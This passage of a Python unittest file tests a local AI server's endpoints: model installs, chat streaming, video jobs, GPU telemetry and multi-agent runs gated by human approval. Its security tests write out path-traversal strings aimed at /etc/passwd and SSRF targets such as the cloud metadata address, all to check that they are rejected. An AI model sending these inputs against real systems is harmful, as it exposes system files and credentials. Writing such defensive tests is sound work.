        call("POST","/workers/"+a+"/heartbeat",row)
        self.assertEqual(status()["status"], "running")
        call("POST","/stop")
        self.assertEqual(status()["status"], "idle")
        self.assertNotIn("distributed:rpc-test",[x["id"] for x in m.get_catalog()["models"]])
        with patch.object(m,"_start_coordinator",side_effect=ValueError("failed")):
            call("POST","/start",start)
            for _ in range(30):
                if status()["status"] == "error":
                    break
                time.sleep(.02)
            self.assertEqual(status()["last_error"],"failed")
        call("DELETE","/workers/"+a)

    @unittest.skipUnless(shutil.which("ffmpeg") and shutil.which("ffprobe"), "FFmpeg required")
    def test_voice_does_not_truncate_film(self):
        import subprocess, wave
        m = self.agent_mod
        key = "film_aabbccddee"
        with tempfile.TemporaryDirectory() as tmp, patch.object(m,"FILM_PROJECTS_DIR",Path(tmp)), \
                patch.object(m,"MEDIA_DIR",Path(tmp)), patch.dict(os.environ,COLABDECK_TTS="custom_wav"):
            folder = Path(tmp)/key
            (folder/"voice").mkdir(parents=True)
            scenes = []
            for i,duration in enumerate([2,3]):
                clip = f"scene{i}.mp4"
                subprocess.run(["ffmpeg","-v","error","-f","lavfi","-i",f"color=s=160x90:r=25:d={duration}",
                                "-c:v","libx264",str(folder/clip)],check=True)
                with wave.open(str(folder/"voice"/f"scene_{i+1:03}.wav"),"wb") as f:
                    f.setparams((1,2,16000,0,"NONE",""))
                    f.writeframes(bytes(8000))
                scenes.append(dict(index=i,clip_path=clip,duration_sec=duration,script_text="hello",status="completed"))
            project = dict(project_id=key,scenes=scenes,voice_enabled=True,title="sample",engine="test")
            m.STATE.film_projects[key] = project
            self.addCleanup(m.STATE.film_projects.pop,key,None)
            m._assemble_project_sync(key)
            self.assertEqual(project["status"],"completed",project.get("last_error"))
            self.assertTrue(project["output_info"]["audio"])
            self.assertAlmostEqual(project["output_info"]["duration"],5,delta=.1)

    def test_per_gpu_telemetry(self) -> None:
        from unittest.mock import patch, Mock
        mod = self.agent_mod
        sample = Mock(returncode=0, stdout="Tesla T4, 15360, 1024, 14336, 1\nTesla T4, 15360, 4096, 11264, 20")
        with patch.object(mod.shutil, "which", return_value="nvidia-smi"), patch.object(mod.subprocess, "run", return_value=sample):
            gpu = mod.probe_gpu()
        self.assertEqual([row["used"] for row in gpu["devices"]], [1, 4])
        self.assertEqual(gpu["vram_total_gb"], 30)

    def test_01_root_and_auth_enforcement(self) -> None:
        code, raw = self._request("GET", "/", auth=False)
        self.assertEqual(code, 200)
        data = json.loads(raw.decode("utf-8"))
        self.assertEqual(data["status"], "ok")
        self.assertNotIn(self.token, raw.decode("utf-8"))

        code_unauth, _ = self._request("GET", "/api/health", auth=False)
        self.assertEqual(code_unauth, 401)

    def test_02_health_and_catalog(self) -> None:
        code, raw = self._request("GET", "/api/health")
        self.assertEqual(code, 200)
        health = json.loads(raw.decode("utf-8"))
        self.assertEqual(health["status"], "ok")
        self.assertTrue(health["ollama_reachable"])
        self.assertIn("gpu", health)
        self.assertIn("ram_total_gb", health)
        self.assertIn("disk_free_gb", health)
        self.assertIn("llama3.2:3b", health["installed_models"])

        code, raw = self._request("GET", "/api/catalog")
        self.assertEqual(code, 200)
        catalog = json.loads(raw.decode("utf-8"))
        models = catalog["models"]
        categories = {m["category"] for m in models}
        self.assertEqual(categories, {"llm", "video25d", "video_gen", "image_gen", "speech_to_text"})
        by_id = {m["id"]: m for m in models}
        self.assertTrue(by_id["llama3.2:3b"]["installed"])
        self.assertIn("compatibility", by_id["wan21-1.3b"])
        self.assertIn("depth-anything-v2-25d", by_id)

    def test_03_install_llm_and_video25d_sse(self) -> None:
        code, raw = self._request("POST", "/api/models/install", {"model_id": "qwen2.5:7b", "category": "llm"})
        self.assertEqual(code, 200)
        events = parse_sse_events(raw.decode("utf-8"))
        self.assertGreaterEqual(len(events), 2)
        self.assertTrue(events[-1]["done"])
        self.assertEqual(events[-1]["percent"], 100.0)

        code, raw = self._request(
            "POST",
            "/api/models/install",
            {"model_id": "depth-anything-v2-25d", "category": "video25d"},
        )
        self.assertEqual(code, 200)
        v_events = parse_sse_events(raw.decode("utf-8"))
        self.assertTrue(v_events[-1]["done"])
        self.assertEqual(v_events[-1]["percent"], 100.0)

    def test_interrupted_chat_preserves_prefix_and_reports_one_error(self) -> None:
        for model in ("test-eof", "test-malformed", "test-invalid"):
            with self.subTest(model=model):
                code, raw = self._request("POST", "/api/chat", {
                    "model": model, "messages": [{"role": "user", "content": "hello"}],
                })
                self.assertEqual(code, 200)
                events = parse_sse_events(raw.decode())
                self.assertEqual([e["token"] for e in events], ["partial", ""])
                self.assertEqual([e["done"] for e in events], [False, True])
                self.assertTrue(events[-1]["error"])

    def test_04_chat_sse_and_openai_compat(self) -> None:
        code, raw = self._request(
            "POST",
            "/api/chat",
            {
                "model": "qwen2.5:7b",
                "messages": [{"role": "user", "content": "مرحبا"}],
                "system_prompt": "أجب باختصار",
            },
        )
        self.assertEqual(code, 200)
        events = parse_sse_events(raw.decode("utf-8"))
        combined = "".join(e.get("token", "") for e in events)
        self.assertIn("<think>", combined)
        self.assertIn("ColabDeck!", combined)
        self.assertTrue(events[-1]["done"])
        self.assertGreater(events[-1]["tokens_per_sec"], 0)

        code, raw = self._request(
            "POST",
            "/v1/chat/completions",
            {
                "model": "qwen2.5:7b",
                "messages": [{"role": "user", "content": "hi"}],
                "stream": False,
            },
        )
        self.assertEqual(code, 200)
        resp = json.loads(raw.decode("utf-8"))
        self.assertEqual(resp["choices"][0]["message"]["content"], "OpenAI compat reply")

    def test_05_parallax25d_and_media_security(self) -> None:
        png_b64 = make_test_png_base64()
        code, raw = self._request(
            "POST",
            "/api/video/parallax25d",
            {
                "image_base64": png_b64,
                "motion": "orbit",
                "duration_sec": 1.0,
                "fps": 12,
                "intensity": 0.05,
                "max_dim": 384,
            },
        )
        self.assertEqual(code, 200)
        res = json.loads(raw.decode("utf-8"))
        self.assertTrue(res["media_id"].startswith("p25d_"))
        self.assertEqual(res["frames"], 12)
        self.assertEqual(res["width"] % 2, 0)
        self.assertEqual(res["height"] % 2, 0)

        code_dl, media_bytes = self._request("GET", res["media_url"])
        self.assertEqual(code_dl, 200)
        self.assertGreater(len(media_bytes), 500)

        # Path traversal attempts must be rejected
        code_bad1, _ = self._request("GET", "/api/media/../../etc/passwd")
        self.assertIn(code_bad1, (400, 404))
        code_bad2, _ = self._request("GET", "/api/media/..%2F..%2Fetc%2Fpasswd")
        self.assertIn(code_bad2, (400, 404))
        code_bad3, _ = self._request("GET", "/api/media/a!")
        self.assertEqual(code_bad3, 400)

    def test_06_video_generate_job_and_lifecycle(self) -> None:
        code, raw = self._request(
            "POST",
            "/api/video/generate",
            {
                "model_id": "wan21-1.3b",
                "prompt": "futuristic desert oasis at sunset",
                "style_preset": "2.5d_anime",
                "num_frames": 12,
                "width": 320,
                "height": 256,
            },
        )
        self.assertEqual(code, 200)
        job = json.loads(raw.decode("utf-8"))
        job_id = job["job_id"]

        final_job = job
        for _ in range(40):
            code_p, raw_p = self._request("GET", f"/api/jobs/{job_id}")
            self.assertEqual(code_p, 200)
            final_job = json.loads(raw_p.decode("utf-8"))
            if final_job["status"] in ("completed", "failed"):
                break
            time.sleep(0.1)

        self.assertEqual(final_job["status"], "completed", msg=str(final_job))
        self.assertEqual(final_job["progress"], 100)
        self.assertIsNotNone(final_job["media_url"])

        code_dl, media_bytes = self._request("GET", final_job["media_url"])
        self.assertEqual(code_dl, 200)
        self.assertGreater(len(media_bytes), 500)

        # Unload & delete
        code_u, _ = self._request("POST", "/api/models/unload")
        self.assertEqual(code_u, 200)

        code_d1, _ = self._request("DELETE", "/api/models/qwen2.5:7b")
        self.assertEqual(code_d1, 200)

        code_d2, _ = self._request("DELETE", "/api/models/depth-anything-v2-25d")
        self.assertEqual(code_d2, 200)

    def test_07_background_install_jobs_and_vision_forwarding(self) -> None:
        # Background LLM install job
        code, raw = self._request(
            "POST",
            "/api/models/install/job",
            {"model_id": "deepseek-r1:8b", "category": "llm"},
        )
        self.assertEqual(code, 200)
        llm_job = json.loads(raw.decode("utf-8"))
        self.assertEqual(llm_job["kind"], "install")
        self.assertTrue(llm_job["job_id"].startswith("inst_"))

        final_llm = llm_job
        for _ in range(40):
            _, r = self._request("GET", f"/api/jobs/{llm_job['job_id']}")
            final_llm = json.loads(r.decode("utf-8"))
            if final_llm["status"] in ("completed", "failed"):
                break
            time.sleep(0.05)
        self.assertEqual(final_llm["status"], "completed", msg=str(final_llm))
        self.assertEqual(final_llm["progress"], 100)

        # Background video25d install job
        code, raw = self._request(
            "POST",
            "/api/models/install/job",
            {"model_id": "depth-anything-v2-25d", "category": "video25d"},
        )
        self.assertEqual(code, 200)
        vid_job = json.loads(raw.decode("utf-8"))
        for _ in range(40):
            _, r = self._request("GET", f"/api/jobs/{vid_job['job_id']}")
            final_vid = json.loads(r.decode("utf-8"))
            if final_vid["status"] in ("completed", "failed"):
                break
            time.sleep(0.05)
        self.assertEqual(final_vid["status"], "completed", msg=str(final_vid))

        # GET /api/jobs lists both install and video jobs sorted newest-first
        code, raw = self._request("GET", "/api/jobs")
        self.assertEqual(code, 200)
        jobs = json.loads(raw.decode("utf-8"))["jobs"]
        kinds = {j.get("kind") for j in jobs}
        self.assertIn("install", kinds)
        self.assertIn("video", kinds)
        timestamps = [j["updated_at"] for j in jobs]
        self.assertEqual(timestamps, sorted(timestamps, reverse=True))

        # Vision image forwarding via /api/chat
        tiny_b64 = make_test_png_base64()
        code, _ = self._request(
            "POST",
            "/api/chat",
            {
                "model": "gemma3:4b",
                "messages": [{"role": "user", "content": "صف الصورة"}],
                "images": [tiny_b64],
            },
        )
        self.assertEqual(code, 200)
        with self.ollama_state.lock:
            last_msgs = (self.ollama_state.last_chat_payload or {}).get("messages", [])
        self.assertTrue(last_msgs and last_msgs[-1].get("images") == [tiny_b64])

    def test_08_v3_multigpu_v1models_custom_catalog_and_post_delete(self) -> None:
        fake_proc = MagicMock(
            returncode=0,
            stdout="Tesla T4, 15360, 100, 15260, 5\nTesla T4, 15360, 200, 15160, 10\n",
        )
        with patch.object(self.agent_mod.shutil, "which", return_value="/usr/bin/nvidia-smi"), patch.object(
            self.agent_mod.subprocess, "run", return_value=fake_proc
        ):
            gpu = self.agent_mod.probe_gpu()
        self.assertTrue(gpu["available"])
        self.assertEqual(gpu["gpu_count"], 2)
        self.assertEqual(gpu["name"], "2x Tesla T4")
        self.assertEqual(gpu["vram_total_gb"], 30.0)
        self.assertEqual(gpu["utilization_pct"], 7.5)

        # GET /v1/models
        code, raw = self._request("GET", "/v1/models")
        self.assertEqual(code, 200)
        v1 = json.loads(raw.decode("utf-8"))
        self.assertEqual(v1["object"], "list")
        v1_ids = {item["id"] for item in v1["data"]}
        self.assertIn("llama3.2:3b", v1_ids)

        # :latest normalization helper
        self.assertTrue(
            self.agent_mod._is_model_installed(
                {"id": "phi4", "repo_or_tag": "phi4", "category": "llm"},
                ["phi4:latest"],
            )
        )

        # Custom Ollama model surfaced in catalog & removed via POST /api/models/delete
        self.ollama_state.add("mycustom-ar:latest")
        code, raw = self._request("GET", "/api/catalog")
        self.assertEqual(code, 200)
        models = json.loads(raw.decode("utf-8"))["models"]
        custom = [m for m in models if m["id"] == "mycustom-ar:latest"]
        self.assertEqual(len(custom), 1)
        self.assertTrue(custom[0]["installed"])
        self.assertIn("custom", custom[0]["tags"])

        code_del, raw_del = self._request("POST", "/api/models/delete", {"model_id": "mycustom-ar:latest"})
        self.assertEqual(code_del, 200)
        self.assertEqual(json.loads(raw_del.decode("utf-8"))["status"], "deleted")
        self.assertNotIn("mycustom-ar:latest", self.ollama_state.models)

    def test_09_v3_parallax_job_chat_cancel_and_cleanup(self) -> None:
        png_b64 = make_test_png_base64()
        code, raw = self._request(
            "POST",
            "/api/video/parallax25d/job",
            {
                "image_base64": png_b64,
                "motion": "dolly_zoom",
                "duration_sec": 1.0,
                "fps": 12,
                "intensity": 0.04,
                "max_dim": 384,
            },
        )
        self.assertEqual(code, 200)
        job = json.loads(raw.decode("utf-8"))
        job_id = job["job_id"]
        self.assertTrue(job_id.startswith("p25d_job_"))

        final_job = job
        for _ in range(40):
            _, r = self._request("GET", f"/api/jobs/{job_id}")
            final_job = json.loads(r.decode("utf-8"))
            if final_job["status"] in ("completed", "failed"):
                break
            time.sleep(0.05)
        self.assertEqual(final_job["status"], "completed", msg=str(final_job))
        self.assertIsNotNone(final_job["media_url"])

        code_dl, media_bytes = self._request("GET", final_job["media_url"])
        self.assertEqual(code_dl, 200)
        self.assertGreater(len(media_bytes), 500)

        # Chat num_ctx & request_id forwarding
        code_c, _ = self._request(
            "POST",
            "/api/chat",
            {
                "model": "llama3.2:3b",
                "messages": [{"role": "user", "content": "اختبار"}],
                "num_ctx": 4096,
                "request_id": "req-v3-ctx",
            },
        )
        self.assertEqual(code_c, 200)
        with self.ollama_state.lock:
            opts = (self.ollama_state.last_chat_payload or {}).get("options", {})
        self.assertEqual(opts.get("num_ctx"), 4096)

        # Chat cancel suppresses queued request cleanly
        code_cancel, raw_cancel = self._request("POST", "/api/chat/cancel", {"request_id": "req-v3-cancel"})
        self.assertEqual(code_cancel, 200)
        self.assertEqual(json.loads(raw_cancel.decode("utf-8"))["status"], "cancelled")
        code_c2, raw_c2 = self._request(
            "POST",
            "/api/chat",
            {
                "model": "llama3.2:3b",
                "messages": [{"role": "user", "content": "ملغي"}],
                "request_id": "req-v3-cancel",
            },
        )
        self.assertEqual(code_c2, 200)
        self.assertEqual(parse_sse_events(raw_c2.decode("utf-8")), [])

        # Media cleanup endpoint
        code_cl, raw_cl = self._request("POST", "/api/media/cleanup")
        self.assertEqual(code_cl, 200)
        cleaned = json.loads(raw_cl.decode("utf-8"))
        self.assertEqual(cleaned["status"], "cleaned")
        self.assertGreaterEqual(cleaned["deleted_files"], 1)

    def test_10_v3_skills_crud_multiagent_and_sandbox(self) -> None:
        # Built-in skills listing and protection
        code, raw = self._request("GET", "/api/skills")
        self.assertEqual(code, 200)
        skills = json.loads(raw.decode("utf-8"))["skills"]
        builtin_ids = {s["id"] for s in skills if s.get("builtin")}
        self.assertEqual(builtin_ids, {"coder", "director_25d", "researcher", "github_publisher",
                                       "ecc_tdd_dev", "ecc_security_review", "ecc_video_pipeline"})

        code_bad_del, _ = self._request("DELETE", "/api/skills/coder")
        self.assertEqual(code_bad_del, 400)

        # Create & delete custom skill
        code_save, raw_save = self._request(
            "POST",
            "/api/skills",
            {
                "name": "Arabic API Helper",
                "description": "يساعد في بناء واجهات FastAPI",
                "instructions": "Write clean FastAPI endpoints with Pydantic.",
                "recommended_tools": ["list_files", "write_file"],
            },
        )
        self.assertEqual(code_save, 200)
        created_id = json.loads(raw_save.decode("utf-8"))["skill"]["id"]

        _, raw_list = self._request("GET", "/api/skills")
        self.assertIn(created_id, {s["id"] for s in json.loads(raw_list.decode("utf-8"))["skills"]})

        code_rm, _ = self._request("DELETE", f"/api/skills/{created_id}")
        self.assertEqual(code_rm, 200)
        _, raw_list2 = self._request("GET", "/api/skills")
        self.assertNotIn(created_id, {s["id"] for s in json.loads(raw_list2.decode("utf-8"))["skills"]})

        # Multi-agent team run with approval gate (approved=True)
        code_run, raw_run = self._request(
            "POST",
            "/api/agent/run",
            {
                "goal": "Build sample plan",
                "model": "qwen2.5:7b",
                "mode": "team",
                "enabled_skills": ["coder"],
                "enabled_tools": ["write_file"],
                "require_approval": True,
            },
        )
        self.assertEqual(code_run, 200)
        run_id = json.loads(raw_run.decode("utf-8"))["run_id"]

        state_run = {}
        for _ in range(40):
            _, r = self._request("GET", f"/api/agent/runs/{run_id}")
            state_run = json.loads(r.decode("utf-8"))
            if state_run["status"] == "awaiting_approval":
                break
            time.sleep(0.05)
        self.assertEqual(state_run["status"], "awaiting_approval", msg=str(state_run))
        self.assertEqual(state_run["pending_action"]["tool"], "write_file")

        code_app, _ = self._request("POST", f"/api/agent/runs/{run_id}/approve", {"approved": True})
        self.assertEqual(code_app, 200)

        for _ in range(40):
            _, r = self._request("GET", f"/api/agent/runs/{run_id}")
            state_run = json.loads(r.decode("utf-8"))
            if state_run["status"] in ("completed", "failed"):
                break
            time.sleep(0.05)
        self.assertEqual(state_run["status"], "completed", msg=str(state_run))
        roles = [s["role"] for s in state_run["steps"]]
        self.assertEqual(roles, ["planner", "worker", "reviewer"])
        self.assertTrue((self.workspace_dir / "agent_plan.md").exists())

        # Multi-agent rejection path (approved=False)
        plan_file = self.workspace_dir / "agent_plan.md"
        plan_file.unlink(missing_ok=True)
        _, raw_rej = self._request(
            "POST",
            "/api/agent/run",
            {
                "goal": "Should not write",
                "model": "qwen2.5:7b",
                "mode": "team",
                "enabled_skills": ["coder"],
                "enabled_tools": ["write_file"],
                "require_approval": True,
            },
        )
        rej_id = json.loads(raw_rej.decode("utf-8"))["run_id"]
        for _ in range(40):
            _, r = self._request("GET", f"/api/agent/runs/{rej_id}")
            rej_state = json.loads(r.decode("utf-8"))
            if rej_state["status"] == "awaiting_approval":
                break
            time.sleep(0.05)
        self.assertEqual(rej_state["status"], "awaiting_approval")
        self._request("POST", f"/api/agent/runs/{rej_id}/approve", {"approved": False, "note": "توقف"})
        for _ in range(40):
            _, r = self._request("GET", f"/api/agent/runs/{rej_id}")
            rej_state = json.loads(r.decode("utf-8"))
            if rej_state["status"] in ("completed", "failed"):
                break
            time.sleep(0.05)
        self.assertEqual(rej_state["status"], "completed")
        self.assertFalse(plan_file.exists())
        self.assertTrue(any("رفض" in s["message"] for s in rej_state["steps"]))

        # Sandbox & SSRF safety checks
        with self.assertRaises(ValueError):
            self.agent_mod._safe_workspace_path("../../etc/passwd")
        self.assertFalse(self.agent_mod._is_public_url("http://127.0.0.1:8765"))
        self.assertFalse(self.agent_mod._is_public_url("http://169.254.169.254/latest/meta-data/"))
        self.assertFalse(self.agent_mod._is_public_url("file:///etc/passwd"))

    def test_11_v31_deadlock_depth_pull_error_dedup_and_sizes(self) -> None:
        # Non-catalog loaded video model delete must NOT deadlock
        with self.agent_mod.STATE.lock:
            self.agent_mod.STATE.installed_video_models.add("custom-vid-x")
            self.agent_mod.STATE.video_pipe_model_id = "custom-vid-x"
            self.agent_mod.STATE.video_pipe = object()
        code, raw = self._request("POST", "/api/models/delete", {"model_id": "custom-vid-x"})
        self.assertEqual(code, 200)
        self.assertEqual(json.loads(raw.decode("utf-8"))["status"], "deleted")
        self.assertIsNone(self.agent_mod.STATE.video_pipe)

        # Deleting depth-anything-v2-25d must clear STATE.depth_pipe
        with self.agent_mod.STATE.lock:
            self.agent_mod.STATE.installed_video_models.add("depth-anything-v2-25d")
            self.agent_mod.STATE.depth_pipe = object()
        code_d, _ = self._request("POST", "/api/models/delete", {"model_id": "depth-anything-v2-25d"})
        self.assertEqual(code_d, 200)
        self.assertIsNone(self.agent_mod.STATE.depth_pipe)

        # Real size_gb surfaced for custom Ollama models
        self.ollama_state.add("sized-custom:latest", size_bytes=int(3.5 * (1024 ** 3)))
        code_cat, raw_cat = self._request("GET", "/api/catalog")
        self.assertEqual(code_cat, 200)
        custom = [m for m in json.loads(raw_cat.decode("utf-8"))["models"] if m["id"] == "sized-custom:latest"]
        self.assertEqual(len(custom), 1)
        self.assertAlmostEqual(custom[0]["size_gb"], 3.5, places=1)
        self.ollama_state.remove("sized-custom:latest")

        # Ollama HTTP 200 NDJSON error must mark install job as failed
        code_err, raw_err = self._request(
            "POST", "/api/models/install/job", {"model_id": "missing-model:latest", "category": "llm"}
        )
        self.assertEqual(code_err, 200)
        err_job_id = json.loads(raw_err.decode("utf-8"))["job_id"]
        final_err = {}
        for _ in range(40):
            _, r = self._request("GET", f"/api/jobs/{err_job_id}")
            final_err = json.loads(r.decode("utf-8"))
            if final_err["status"] in ("completed", "failed"):
                break
            time.sleep(0.05)
        self.assertEqual(final_err["status"], "failed", msg=str(final_err))
        self.assertIn("file does not exist", final_err.get("error") or "")

        # Duplicate install request for active model returns same job_id
        _, r1 = self._request("POST", "/api/models/install/job", {"model_id": "slow-dedup:latest", "category": "llm"})
        _, r2 = self._request("POST", "/api/models/install/job", {"model_id": "slow-dedup:latest", "category": "llm"})
        j1 = json.loads(r1.decode("utf-8"))["job_id"]
        j2 = json.loads(r2.decode("utf-8"))["job_id"]
        self.assertEqual(j1, j2)
        for _ in range(40):
            _, rr = self._request("GET", f"/api/jobs/{j1}")
            if json.loads(rr.decode("utf-8"))["status"] in ("completed", "failed"):
                break
            time.sleep(0.05)

        # Unload all queries /api/ps
        self.ollama_state.unloaded.clear()
        code_u, raw_u = self._request("POST", "/api/models/unload")
        self.assertEqual(code_u, 200)
        self.assertIn("llama3.2:3b", json.loads(raw_u.decode("utf-8"))["unloaded_models"])

    def test_12_v31_exif_animatediff_ssrf_redirect_and_sanitized_env(self) -> None:
        # AnimateDiff frame cap <= 32
        w, h, f = self.agent_mod._align_video_params("animatediff-2.5d", 640, 384, 49)
        self.assertEqual((w, h, f), (640, 384, 32))

        # EXIF orientation 6 (90 deg CW -> landscape raw 200x100 becomes portrait 100x200)
        img = Image.new("RGB", (200, 100), (20, 120, 200))
        exif = img.getexif()
        exif[274] = 6  # Orientation: Rotate 90 CW
        buf = io.BytesIO()
        img.save(buf, format="JPEG", exif=exif.tobytes())
        b64 = base64.b64encode(buf.getvalue()).decode("ascii")
        decoded = self.agent_mod.decode_base64_image(b64)
        self.assertEqual(decoded.size, (100, 200))

        # SKILLS_FILE lives outside WORKSPACE_DIR
        self.assertNotIn(self.workspace_dir.resolve(), self.agent_mod.SKILLS_FILE.resolve().parents)

        # _SafeRedirectHandler blocks redirect to loopback 127.0.0.1
        handler = self.agent_mod._SafeRedirectHandler(max_redirects=3)
        with self.assertRaises(self.agent_mod.urllib.error.HTTPError):
            handler.redirect_request(None, None, 302, "Found", {}, "http://127.0.0.1:8765/api/health")

        # run_command must strip COLABDECK_TOKEN from subprocess environment
        out, _ = self.agent_mod._execute_tool("run_command", {"command": "echo TOKEN=${COLABDECK_TOKEN:-STRIPPED}"}, None)
        self.assertIn("TOKEN=STRIPPED", out)
        self.assertNotIn(self.token, out)

        # _extract_tool_call handles triple backticks nested inside JSON string
        nested_reply = (
            '```json\n'
            '{"tool": "write_file", "args": {"path": "README.md", "content": "Hello\\n```py\\nprint(1)\\n```"}}\n'
            '```'
        )
        extracted = self.agent_mod._extract_tool_call(nested_reply)
        self.assertIsNotNone(extracted)
        assert extracted is not None
        self.assertEqual(extracted[0], "write_file")
        self.assertIn("```py", extracted[1]["content"])

    def test_13_v31_workspace_agent_cancel_openai_multimodal_and_launcher(self) -> None:
        # Arabic skill name produces deterministic ID (same ID on re-save)
        _, s1 = self._request(
            "POST",
            "/api/skills",
            {"name": "مهندس اختبار", "description": "وصف", "instructions": "Test instructions for Arabic skill."},
        )
        _, s2 = self._request(
            "POST",
            "/api/skills",
            {"name": "مهندس اختبار", "description": "وصف محدث", "instructions": "Updated instructions."},
        )
        id1 = json.loads(s1.decode("utf-8"))["skill"]["id"]
        id2 = json.loads(s2.decode("utf-8"))["skill"]["id"]
        self.assertEqual(id1, id2)
        self._request("DELETE", f"/api/skills/{id1}")

        # Workspace file listing hides .git and dotfiles
        git_dir = self.workspace_dir / ".git"
        git_dir.mkdir(exist_ok=True)
        (git_dir / "config").write_text("hidden", encoding="utf-8")
        (self.workspace_dir / ".env").write_text("SECRET=1", encoding="utf-8")
        (self.workspace_dir / "notes.md").write_text("# Notes\nColabDeck v3.1", encoding="utf-8")

        tool_list, _ = self.agent_mod._execute_tool("list_files", {}, None)
        self.assertIn("notes.md", tool_list)
        self.assertNotIn(".git", tool_list)
        self.assertNotIn(".env", tool_list)

        code_wf, raw_wf = self._request("GET", "/api/workspace/files")
        self.assertEqual(code_wf, 200)
        paths = [f["path"] for f in json.loads(raw_wf.decode("utf-8"))["files"]]
        self.assertIn("notes.md", paths)
        self.assertNotIn(".env", paths)

        code_fc, raw_fc = self._request("GET", "/api/workspace/file?path=notes.md")
        self.assertEqual(code_fc, 200)
        self.assertIn("ColabDeck v3.1", json.loads(raw_fc.decode("utf-8"))["content"])

        code_esc, _ = self._request("GET", "/api/workspace/file?path=../../etc/passwd")
        self.assertEqual(code_esc, 400)

        # Agent cancel unlocks awaiting_approval immediately and GET /api/agent/runs lists it
        _, raw_run = self._request(
            "POST",
            "/api/agent/run",
            {
                "goal": "Will cancel",
                "model": "qwen2.5:7b",
                "mode": "team",
                "enabled_skills": ["coder"],
                "enabled_tools": ["write_file"],
                "require_approval": True,
            },
        )
        run_id = json.loads(raw_run.decode("utf-8"))["run_id"]
        for _ in range(40):
            _, r = self._request("GET", f"/api/agent/runs/{run_id}")
            if json.loads(r.decode("utf-8"))["status"] == "awaiting_approval":
                break
            time.sleep(0.05)

        code_c, _ = self._request("POST", f"/api/agent/runs/{run_id}/cancel")
        self.assertEqual(code_c, 200)

        cancelled_state = {}
        for _ in range(40):
            _, r = self._request("GET", f"/api/agent/runs/{run_id}")
            cancelled_state = json.loads(r.decode("utf-8"))
            if cancelled_state["status"] == "cancelled":
                break
            time.sleep(0.05)
        self.assertEqual(cancelled_state["status"], "cancelled")

        code_runs, raw_runs = self._request("GET", "/api/agent/runs")
        self.assertEqual(code_runs, 200)
        self.assertIn(run_id, [r["run_id"] for r in json.loads(raw_runs.decode("utf-8"))["runs"]])

        # OpenAI multimodal array content normalization
        tiny_b64 = make_test_png_base64()
        code_oai, _ = self._request(
            "POST",
            "/v1/chat/completions",
            {
                "model": "gemma3:4b",
                "messages": [
                    {
                        "role": "user",
                        "content": [
                            {"type": "text", "text": "وصف الصورة"},
                            {"type": "image_url", "image_url": {"url": f"data:image/png;base64,{tiny_b64}"}},
                        ],
                    }
                ],
                "stream": False,
            },
        )
        self.assertEqual(code_oai, 200)
        with self.ollama_state.lock:
            last_msgs = (self.ollama_state.last_chat_payload or {}).get("messages", [])
        self.assertEqual(last_msgs[-1]["content"], "وصف الصورة")
        self.assertEqual(last_msgs[-1]["images"], [tiny_b64])

        # start_server.py host display logic
        import start_server

        self.assertEqual(start_server.resolve_display_host("127.0.0.1"), "127.0.0.1")
        self.assertEqual(start_server.resolve_display_host("localhost"), "localhost")
        with patch.object(start_server, "detect_lan_ip", return_value="192.168.1.42"):
            self.assertEqual(start_server.resolve_display_host("0.0.0.0"), "192.168.1.42")

    def test_14_v32_frames_i2v_ssrf_cancel_and_launchers(self) -> None:
        # 5D array-like output.frames flattening without numpy dependency
        class FakeArray:
            def __init__(self, shape: Tuple[int, ...], items: Any) -> None:
                self.shape = shape
                self.ndim = len(shape)
                self._items = items

            def __len__(self) -> int:
                return self.shape[0]

            def __getitem__(self, idx: int) -> Any:
                return self._items[idx]

        f1, f2 = Image.new("RGB", (16, 16), (1, 2, 3)), Image.new("RGB", (16, 16), (4, 5, 6))
        fake_4d = FakeArray((2, 16, 16, 3), [f1, f2])
        fake_5d = FakeArray((1, 2, 16, 16, 3), [fake_4d])
        self.assertEqual(self.agent_mod._extract_video_frames(fake_5d), [f1, f2])
        self.assertEqual(self.agent_mod._extract_video_frames([[f1, f2]]), [f1, f2])
        self.assertEqual(self.agent_mod._extract_video_frames([f1, f2]), [f1, f2])

        # SSRF guard blocks CGNAT (100.64.0.1) and IPv4-mapped loopback (::ffff:127.0.0.1)
        fake_cgnat = [(2, 1, 6, "", ("100.64.0.1", 0))]
        fake_mapped = [(10, 1, 6, "", ("::ffff:127.0.0.1", 0, 0, 0))]
        with patch.object(self.agent_mod.socket, "getaddrinfo", return_value=fake_cgnat):
            self.assertFalse(self.agent_mod._is_public_url("http://cgnat.example/"))
        with patch.object(self.agent_mod.socket, "getaddrinfo", return_value=fake_mapped):
            self.assertFalse(self.agent_mod._is_public_url("http://mapped.example/"))

        # _update_agent_run must not overwrite cancelled status
        rid = "agent_cancel_guard"
        with self.agent_mod.STATE.lock:
            self.agent_mod.STATE.agent_runs[rid] = {
                "run_id": rid,
                "status": "cancelled",
                "cancelled": True,
                "steps": [],
                "updated_at": time.time(),
            }
        self.agent_mod._update_agent_run(rid, status="completed", final_answer="late")
        with self.agent_mod.STATE.lock:
            self.assertEqual(self.agent_mod.STATE.agent_runs[rid]["status"], "cancelled")
            self.agent_mod.STATE.agent_runs.pop(rid, None)

        # _delete_model_impl clears :i2v video_pipe cache and :latest-normalized active_llm
        with self.agent_mod.STATE.lock:
            self.agent_mod.STATE.installed_video_models.add("wan22-5b")
            self.agent_mod.STATE.video_pipe_model_id = "wan22-5b:i2v"
            self.agent_mod.STATE.video_pipe = object()
        code_v, _ = self._request("POST", "/api/models/delete", {"model_id": "wan22-5b"})
        self.assertEqual(code_v, 200)
        self.assertIsNone(self.agent_mod.STATE.video_pipe)

        self.ollama_state.add("normtest:latest")
        with self.agent_mod.STATE.lock:
            self.agent_mod.STATE.active_llm = "normtest"
        code_l, _ = self._request("POST", "/api/models/delete", {"model_id": "normtest:latest"})
        self.assertEqual(code_l, 200)
        self.assertIsNone(self.agent_mod.STATE.active_llm)

        # start_server.py local connect host resolution
        import start_server

        self.assertEqual(start_server.resolve_local_connect_host("0.0.0.0"), "127.0.0.1")
        self.assertEqual(start_server.resolve_local_connect_host("::"), "127.0.0.1")
        self.assertEqual(start_server.resolve_local_connect_host("192.168.1.50"), "192.168.1.50")

        # Notebook _has_module must safely return False for missing parent packages
        import build_notebook

        nb = build_notebook.build_notebook("colab")
        cell_src = "".join(nb["cells"][1]["source"])
        start_idx = cell_src.index("def _has_module(")
        end_idx = cell_src.index("pkg_map = [")
        ns: Dict[str, Any] = {"importlib": __import__("importlib.util")}
        exec(cell_src[start_idx:end_idx], ns)
        self.assertFalse(ns["_has_module"]("nonexistent_parent_xyz.protobuf"))
        self.assertTrue(ns["_has_module"]("json"))

    def test_gpu_orchestrator_telemetry_plan_and_import(self) -> None:
        from unittest import mock

